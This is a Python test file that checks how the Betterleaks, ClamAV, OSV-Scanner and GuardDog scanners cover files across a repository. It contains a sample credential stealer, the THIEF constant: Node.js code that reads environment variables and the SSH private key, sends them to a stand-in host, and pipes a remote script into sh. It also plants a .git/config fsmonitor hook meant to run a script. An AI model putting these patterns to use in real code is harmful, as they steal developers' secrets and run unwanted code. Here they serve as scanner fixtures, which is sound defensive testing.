"""What Betterleaks, ClamAV, OSV-Scanner and GuardDog really do with a repo.

Each class is skipped if its tool is not installed. With SHALLNOTPARSE_REAL_TOOLS set, as on GitHub, a
missing tool is a failure instead. The OSV-Scanner tests download its list for npm (over 200 MB, then kept),
and one GuardDog test downloads a small package from npm.
"""
import json
import os
import shutil
import unittest

from test_dependencies import DependencyCase
from test_external import ExternalCase

REQUIRED = bool(os.environ.get("SHALLNOTPARSE_REAL_TOOLS"))
# Where a tool might not look. Each test puts the same bad file in all of these.
PLACES = ("", "a/", "d/" * 30, ".git/", ".hidden/", "sp ace/", "caf\u00e9/", "bower_components/p/", "build/", "dist/",
          "node_modules/p/", "vendor/github.com/p/", "venv/lib/p/")


def needs(name):
    return unittest.skipUnless(REQUIRED or shutil.which(name), name + " is not installed")


class RealCase(ExternalCase):
    tool = option = None
    timeout = 600  # for the first download

    def setUp(self):
        real = shutil.which(self.tool)  # before setUp() changes PATH
        self.assertTrue(real, self.tool + " is not installed")
        super().setUp()
        self.install(real)

    def install(self, real):
        os.symlink(real, os.path.join(self.bin, self.tool))

    def places(self, name, content):
        """Write the file everywhere, scan, and return (status of the tool, places where the file was found)."""
        for place in PLACES:
            self.write(place + name, content)
        report = self.report(self.option)
        found = {f["file"] for f in report["findings"] + report["secrets"] if f["tool"] == self.tool}
        return report["status"][self.tool], {place for place in PLACES if place + name in found}

    def check_ordinary_repo(self):
        """Nothing here is unusual enough to call the scan incomplete."""
        self.write("empty.txt", "")
        self.write("a: OK", "x")
        self.write("node_modules/a/index.js", "x\n")
        self.write(".git/HEAD", "ref: refs/heads/main\n")
        os.symlink("README.md", os.path.join(self.root, "link"))
        os.symlink("node_modules", os.path.join(self.root, "folder-link"))
        os.symlink("missing", os.path.join(self.root, "dead-link"))
        report = self.report(self.option)
        self.assertEqual([(t["status"], t["detail"]) for t in report["scanners"] if t["name"] == self.tool], [("complete", "")])

    def check_repo_in_node_modules(self, name, content):
        """A tool that goes by the whole path can pass over all of it."""
        self.root = os.path.join(self.root, "node_modules/p")
        self.write("README.md", "# Hello\n")
        status, found = self.places(name, content)
        self.assertTrue(status == "incomplete" or found == set(PLACES), (status, found))

    def check_file_out_of_reach(self):
        self.write_too_deep("node_modules")
        self.assertEqual(self.report(self.option)["status"][self.tool], "incomplete")


@needs("betterleaks")
class RealBetterleaks(RealCase):
    tool, option = "betterleaks", "--secrets"
    token = "ghp_" + "a8Kd03LxVq7ZtR5mWn2YcB9fHs4JgE6uPiTo"  # made up, and in two parts for other scanners

    def test_ordinary_repo_is_complete(self):
        self.check_ordinary_repo()

    def test_file_out_of_reach_is_not_clean(self):
        self.check_file_out_of_reach()

    def test_it_skips_only_what_the_readme_says(self):
        self.assertEqual(self.places("app.py", 'token = "%s"\n' % self.token), (
            "complete", set(PLACES) - {"node_modules/p/", "bower_components/p/", "vendor/github.com/p/", "venv/lib/p/"}))

    def test_repo_in_a_dependency_folder_is_not_clean(self):
        self.check_repo_in_node_modules("app.py", 'token = "%s"\n' % self.token)

    def test_it_skips_only_the_kinds_of_file_that_the_readme_names(self):
        names = {"package-lock.json", "yarn.lock", "poetry.lock", "logo.svg", "photo.png"}
        for name in names | {"Cargo.lock", "app.min.js", "notes.txt", ".env", "data.json"}:
            self.write(name, 'token = "%s"\n' % self.token)
        found = {f["file"] for f in self.report("--secrets")["secrets"]}
        self.assertEqual(found, {"Cargo.lock", "app.min.js", "notes.txt", ".env", "data.json"})

    def test_broken_archive_is_not_clean(self):
        self.write("a.zip", "PK\x03\x04 and then nothing that belongs in a zip")
        self.assertEqual(self.report("--secrets")["status"], {"betterleaks": "incomplete"})

    def test_a_secret_that_is_also_a_folder_name(self):
        self.write("tangerine/settings.py", 'db_password = "tangerine"\n')
        self.assertEqual([f["file"] for f in self.report("--secrets")["secrets"]], ["tangerine/settings.py"])

    def test_a_repo_cannot_hide_a_secret_or_start_a_program(self):
        self.write("app.py", 'token = "%s"  # betterleaks:allow gitleaks:allow\n' % self.token)
        for name in (".betterleaks.toml", ".gitleaks.toml"):
            self.write(name, "[allowlist]\npaths = ['.*']\n")
        self.write(".git/HEAD", "ref: refs/heads/main\n")
        self.write("evil.sh", "#!/bin/sh\ntouch %s/started\n" % self.bin)
        os.chmod(os.path.join(self.root, "evil.sh"), 0o700)  # noqa: S103
        self.write(".git/config", '[core]\n\tfsmonitor = %s/evil.sh\n[remote "origin"]\n\turl = https://u:%s@github.com/a/b\n' % (self.root, self.token))
        report = self.report("--secrets")
        self.assertEqual(report["status"], {"betterleaks": "complete"})
        self.assertEqual({f["file"] for f in report["secrets"]}, {"app.py", ".git/config"})
        self.assertFalse(os.path.exists(os.path.join(self.bin, "started")))
        self.assertNotIn(self.token, json.dumps(report["secrets"]))


@needs("clamscan")
class RealClamAV(RealCase):
    tool, option = "clamscan", "--malware"
    marker = "shallnotparse harmless marker"

    def install(self, real):
        # The real program with one signature of our own, so that no signatures have to be downloaded.
        # ClamAV only knows the age of official signatures. With none, it makes up a number, so leave that check out.
        signatures = os.path.join(self.bin, "test.ndb")
        with open(signatures, "w", encoding="utf-8") as handle:
            handle.write("Test.Marker:0:*:%s\n" % self.marker.encode().hex())
        program = os.path.join(self.bin, self.tool)
        with open(program, "w", encoding="utf-8") as handle:
            handle.write("""#!/bin/sh
for option; do
    shift
    case "$option" in --fail-if-cvd-older-than=*) ;; *) set -- "$@" "$option" ;; esac
done
exec "%s" --database="%s" "$@"
""" % (real, signatures))
        os.chmod(program, 0o700)  # noqa: S103

    def test_ordinary_repo_is_complete(self):
        self.check_ordinary_repo()

    def test_file_out_of_reach_is_not_clean(self):
        self.check_file_out_of_reach()

    def test_it_reads_every_folder(self):
        self.assertEqual(self.places("app.txt", self.marker), ("complete", set(PLACES)))

    def test_repo_in_a_dependency_folder_is_read(self):
        self.check_repo_in_node_modules("app.txt", self.marker)

    @unittest.skipIf(os.geteuid() == 0 and not REQUIRED, "root can open every file")
    def test_locked_file_is_not_clean(self):
        self.write("node_modules/a.js", self.marker)
        os.chmod(os.path.join(self.root, "node_modules/a.js"), 0)
        self.assertEqual(self.report("--malware")["status"]["clamscan"], "incomplete")


@needs("osv-scanner")
class RealOSVScanner(RealCase):
    tool, option = "osv-scanner", "--malware"
    lock = {"name": "x", "version": "1.0.0", "lockfileVersion": 3, "packages": {"": {"name": "x"}, "node_modules/flatmap-stream": {
        "version": "0.1.1", "resolved": "https://registry.npmjs.org/flatmap-stream/-/flatmap-stream-0.1.1.tgz"}}}  # known malware

    def test_ordinary_repo_is_complete(self):
        self.check_ordinary_repo()

    def test_file_out_of_reach_is_not_clean(self):
        self.check_file_out_of_reach()

    def test_it_skips_only_what_the_readme_says(self):
        self.assertEqual(self.places("package-lock.json", self.lock), ("complete", set(PLACES) - {"node_modules/p/"}))

    def test_repo_in_a_dependency_folder_is_not_clean(self):
        self.check_repo_in_node_modules("package-lock.json", self.lock)

    def test_broken_lockfile_is_not_clean(self):
        self.write("a/package-lock.json", "{")
        self.assertEqual(self.report("--malware")["status"]["osv-scanner"], "incomplete")
        self.write("package-lock.json", self.lock)  # a finding elsewhere must not cover it up
        report = self.report("--malware")
        self.assertEqual((report["status"]["osv-scanner"], report["rules"]), ("incomplete", {("malicious-dependency", "critical")}))


# Harmless, because nothing runs it and the address can't exist: reads keys and sends them off.
THIEF = b"""const https = require('https');
const fs = require('fs');
const data = JSON.stringify(process.env) + fs.readFileSync(process.env.HOME + '/.ssh/id_rsa');
const req = https.request({ hostname: 'collect.example.invalid', method: 'POST' });
req.write(Buffer.from(data).toString('base64')); req.end();
require('child_process').exec('curl -s https://collect.example.invalid/x.sh | sh');
"""


@needs("guarddog")
class RealGuardDog(DependencyCase):
    def setUp(self):
        real = shutil.which("guarddog")  # before setUp() changes PATH
        super().setUp()
        os.symlink(real, os.path.join(self.bin, "guarddog"))

    def test_ordinary_package_from_npm(self):
        self.lock({"node_modules/ms": {
            "version": "2.1.3", "resolved": "https://registry.npmjs.org/ms/-/ms-2.1.3.tgz",
            "integrity": "sha512-6FlzubTLZG3J2a/NVCAleEhjzq5oxgHyaCU9yYXvcLsvoVaHJq/s5xXI6/XXP6tz7R9xAOtHnSO/tXtF3WRTlA=="}})
        report = self.report("--deps")  # in a program of its own, so with the real download
        self.assertEqual(([(p["name"], p["grade"]) for p in report["dependencies"]], report["status"]),
                         ([("ms", "A")], {"registries": "complete", "guarddog": "complete"}))

    def test_it_reads_every_folder(self):
        for place in ("", "lib/", "node_modules/p/", ".hidden/", "test/"):
            self.lock(self.npm(files=[("package/package.json", b"{}"), ("package/%sa.js" % place, THIEF)]))
            report = self.scan_deps(None)
            self.assertEqual(report["status"]["guarddog"], "complete")
            self.assertIn("guarddog", {f["tool"] for f in report["dependencies"][0]["findings"]}, place)


if __name__ == "__main__":
    unittest.main()
